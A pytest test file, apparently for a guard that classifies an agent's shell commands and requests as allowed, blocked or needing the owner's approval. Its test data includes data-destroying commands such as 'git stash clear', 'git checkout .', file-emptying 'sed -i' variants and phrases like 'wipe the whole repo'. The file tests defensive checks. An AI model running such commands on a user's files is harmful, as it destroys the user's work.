    for command in ("git stash drop", "git stash clear", "git stash drop stash@{0}"):
        known, unknown = actions(db, git_repo, command)
        assert not unknown and known == [("delete", "data/orders/oct.csv"), ("delete", "src/list.txt")], command
        assert decide(db, git_repo, "r8-stash", command) == "block", command
    assert decide(db, git_repo, "r8-stash", "git stash list") == "allow"


def test_discarding_order_data_is_blocked_and_a_backup_lets_a_source_file_go(db, git_repo):
    assert decide(db, git_repo, "r8-git", "git checkout .") == "block"
    assert decide(db, git_repo, "r8-git", "git restore src/list.txt") == "do_first"
    assert decide(db, git_repo, "r8-git", "./scripts/backup.sh src/list.txt") == "allow"
    assert decide(db, git_repo, "r8-git", "git restore src/list.txt") == "allow"


@pytest.mark.parametrize("command", [
    "git clean -n", "git clean --dry-run -d", "git clean -nd", "git clean -dnx",
    "git restore --staged src/list.txt",         # the file on disk keeps its changes
    "git checkout -- dist/app.js",               # no change to lose
    "git checkout -b feature", "git status", "git stash list", "git diff",
])
def test_git_commands_that_lose_nothing_still_pass(db, git_repo, command):
    assert decide(db, git_repo, "r8-git-ok", command) == "allow", command


def test_stashing_the_owners_changes_to_order_data_asks(db, git_repo):
    # The stash keeps them (nothing is lost), but they leave the files: the owner is asked (tests/test_git_history.py).
    assert decide(db, git_repo, "r8-git-stash", "git stash") == "ask"


@pytest.mark.parametrize("command", ["sed -i '' d src/list.txt", "sed -i.bak d src/list.txt", "sed -i '' '1,$d' src/list.txt",
                                     "sed -i .bak d src/list.txt", "sed -ni.bak '' src/list.txt"])
def test_sed_with_a_backup_suffix_still_empties_the_file(db, repo, command):
    found, unknown = actions(db, repo, command)
    assert not unknown and ("delete", "src/list.txt") in found, (found, unknown)


def test_sed_with_a_backup_suffix_that_keeps_lines_is_an_edit(db, repo):
    found, _ = actions(db, repo, "sed -i '' 's/a/b/' src/list.txt")
    assert found == [("file.write", "src/list.txt")]


def test_words_that_reach_the_whole_repo_meet_its_forbids(db, repo):
    for text in ("clean up everything in the repo", "delete all files", "wipe the whole repo"):
        verdicts = cli.describe(db, repo, text, "r8-words")
        assert max((v.decision for _, _, v in verdicts), key=cli.ORDER.get) == "block", text
    verdicts = cli.describe(db, repo, "delete everything in dist", "r8-words")
    assert [v.decision for _, _, v in verdicts] == ["allow"]
